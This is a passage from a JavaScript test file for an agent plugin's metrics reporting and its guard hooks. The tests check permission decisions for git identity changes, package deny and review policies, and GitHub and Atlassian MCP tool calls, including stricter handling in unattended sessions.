    at(2, { session: "b", kind: "guard", decision: "ask", rule: "merge-rebase", tool: "Bash" }),
    at(3, { session: "c", kind: "stop-check", findings: 4, patterns: [
      { rule: "print() in application code (use logging)", source: "builtin", ext: "py", count: 3 },
      { rule: "no calls to the Acme billing SDK", source: "project", ext: "py", count: 1 },
    ] }),
    at(4, { session: "d", kind: "stop-check", findings: 1, patterns: [{ rule: "no calls to the Acme billing SDK", source: "project", ext: "py", count: 1 }] }),
    at(4, { session: "d", kind: "lint", component: "payroll-api", ext: "py", problems: 2 }),
    at(4, { session: "d", kind: "command", name: "engineering-squad-astro:ticket" }),
    at(4, { session: "d", kind: "agent", name: "engineering-squad-astro:reviewer", unattended: true }),
    at(4, { session: "d", kind: "skill", name: "engineering-squad-astro:verify" }),
  ];

  it("parses arguments the way the command passes them", () => {
    assert.deepEqual(parseArgs([]), { days: 30, anonymous: false, json: false, save: false, root: null });
    assert.deepEqual(parseArgs(["7", "anonimo", "--save"]), { days: 7, anonymous: true, json: false, save: true, root: null });
    assert.equal(parseArgs(["--days", "0"]).days, 0);
    assert.equal(parseArgs(["--days", "-3"]).days, 30);
  });

  it("reads both files, skips bad lines and filters by period", () => {
    const dir = tempDir();
    writeFile(dir, ".claude/engineering-squad-astro/metrics.1.jsonl", `${JSON.stringify(at(1, { kind: "agent", name: "old" }))}\nnot json\n`);
    writeFile(dir, ".claude/engineering-squad-astro/metrics.jsonl", `${JSON.stringify(at(20, { kind: "agent", name: "new" }))}\n{"kind":"x"}\n\n`);
    const now = Date.parse("2026-10-24T00:00:00Z");
    assert.deepEqual(readEvents(dir, 10, now).events.map((e) => e.name), ["new"]);
    const all = readEvents(dir, 0, now);
    assert.deepEqual(all.events.map((e) => e.name), ["old", "new"]);
    assert.equal(all.invalid, 2);
  });

  it("aggregates and ranks the most repeated patterns", () => {
    const report = aggregate(fixture);
    assert.equal(report.sessions, 4);
    assert.equal(report.unattendedSessions, 2);
    assert.equal(report.guard.deny.get("push"), 3);
    assert.equal(report.guard.denyUnattended.get("push"), 1);
    assert.equal(report.guard.ask.get("merge-rebase"), 1);
    assert.equal(report.stopCheck.turns, 2);
    assert.equal(report.stopCheck.findings, 5);
    assert.deepEqual(report.patterns.map((p) => [p.source, p.rule, p.count, p.sessions]), [
      ["guard", "push", 3, 2],
      ["stop-check", "print() in application code (use logging)", 3, 1],
      ["stop-check", "no calls to the Acme billing SDK", 2, 2], // ties with lint (2): more sessions wins
    ]);
    assert.match(report.patterns[0].hint, /agent\/<name>/);
  });

  it("anonymizes component names and project rules, not built-in rules", () => {
    const text = JSON.stringify(toJson(anonymize(aggregate(fixture)), { days: 30 }));
    assert.doesNotMatch(text, /payroll|Acme|"a"|"b"|"c"|"d"/);
    assert.match(text, /component-1/);
    assert.match(text, /project rule #1/);
    assert.match(text, /print\(\) in application code/);
    assert.match(text, /"anonymous":true/);
  });

  it("renders markdown with the patterns first and explains an empty period", () => {
    const markdown = toMarkdown(aggregate(fixture), { days: 30 });
    assert.ok(markdown.indexOf("## Most repeated patterns") < markdown.indexOf("## Guardrails"));
    assert.match(markdown, /\| push \| 3 \|/);
    assert.match(markdown, /Sessions: 4 \(2 unattended\)/);
    assert.match(toMarkdown(aggregate([]), { days: 7 }), /No events in this period[\s\S]*ENGINEERING_SQUAD_ASTRO_METRICS=off/);
  });

  it("runs as a command and saves only under the metrics folder", () => {
    const dir = tempDir();
    writeFile(dir, ".claude/engineering-squad-astro/metrics.jsonl", `${fixture.map((e) => JSON.stringify({ ...e, ts: new Date().toISOString() })).join("\n")}\n`);
    const script = join(SCRIPTS, "..", "..", "skills", "report", "report.mjs");
    const run = (...args) => spawnSync(process.execPath, [script, ...args], { cwd: dir, encoding: "utf8", env: { ...process.env, CLAUDE_PROJECT_DIR: dir } });
    const md = run("30", "anonymous", "--save");
    assert.equal(md.status, 0, md.stderr);
    assert.match(md.stdout, /Engineering Squad metrics report \(anonymous\)/);
    assert.match(md.stdout, /Saved to .*\.claude[/\\]engineering-squad-astro[/\\]reports[/\\]report-\d{4}-\d{2}-\d{2}-anonymous\.md/);
    const json = JSON.parse(run("--json").stdout);
    assert.equal(json.guard.deny.push, 3);
  });
});

// Astro edition: identity queries are allowed; mutations are denied.
it("protects the configured git identity",()=>{
  const dir=tempDir();
  assert.equal(guardIn(dir,"Bash",{command:"git config user.name"}).json?.hookSpecificOutput?.permissionDecision??"allow","allow");
  assert.equal(guardIn(dir,"Bash",{command:"git config user.name Other"}).json?.hookSpecificOutput?.permissionDecision,"deny");
});

describe("Astro-specific hooks", () => {
  it("enforces project package deny/review policy in command and manifest edits", () => {
    const dir=tempDir();
    writeFile(dir,".claude/engineering-squad-astro.json",JSON.stringify({dependencies:{denied:["blocked-package","@blocked/*"],review:["review-package"]}}));
    const policy=(tool_name,tool_input,env={})=>runHook("dependency-policy.mjs",{tool_name,tool_input,cwd:dir},env);
    assert.equal(decision(policy("Bash",{command:"pnpm add blocked-package@1.0.0"})),"deny");
    assert.equal(decision(policy("Bash",{command:"npm install @blocked/example@2.0.0"})),"deny");
    assert.equal(decision(policy("Bash",{command:"pnpm add review-package"})),"ask");
    assert.equal(decision(policy("Bash",{command:"pnpm add review-package"},{ENGINEERING_SQUAD_ASTRO_UNATTENDED:"1"})),"deny");
    assert.equal(decision(policy("Write",{file_path:join(dir,"package.json"),content:JSON.stringify({dependencies:{"blocked-package":"1.0.0"}})})),"deny");
    assert.equal(decision(policy("Bash",{command:"pnpm add astro"})),"allow");
  });
  it("build hook is opt-in and ignores read-only agents", () => {
    const dir=tempDir();
    writeFile(dir,".claude/engineering-squad-astro.json",JSON.stringify({subagentBuild:false,components:[{name:"web",path:".",stack:"astro"}]}));
    assert.equal(runHook("verify-build.mjs",{cwd:dir,agent_type:"astro-engineer"}).json,null);
    writeFile(dir,".claude/engineering-squad-astro.json",JSON.stringify({subagentBuild:true,components:[{name:"web",path:".",stack:"astro"}]}));
    assert.equal(runHook("verify-build.mjs",{cwd:dir,agent_type:"security"}).json,null);
  });
  it("blocks restored GitHub MCP repository writes", () => {
    for(const tool of ["mcp__github__push_files","mcp__github__create_or_update_file","mcp__github__create_branch","mcp__github__merge_pull_request"])
      assert.equal(decision(fileTool(tool,{})),"deny",tool);
    assert.equal(decision(fileTool("mcp__github__get_file_contents",{})),"allow");
  });
});

it("restored MCP permissions preserve read, approval and deny boundaries",()=>{
 const dir=tempDir();
 const call=(tool,env={})=>decision(runHook("guard.mjs",{tool_name:tool,tool_input:{},cwd:dir},env));
 const ns="mcp__plugin_engineering-squad-astro_";
 assert.equal(call(ns+"github__get_file_contents"),"allow");
 assert.equal(call(ns+"github__create_pull_request"),"ask");
 assert.equal(call(ns+"github__add_issue_comment"),"ask");
 assert.equal(call(ns+"github__add_issue_comment",{ENGINEERING_SQUAD_ASTRO_UNATTENDED:"1"}),"deny");
 assert.equal(call(ns+"github__pull_request_review_write"),"deny");
 assert.equal(call(ns+"atlassian__deleteIssue"),"deny");
 assert.equal(call(ns+"atlassian__getJiraIssue"),"allow");
});
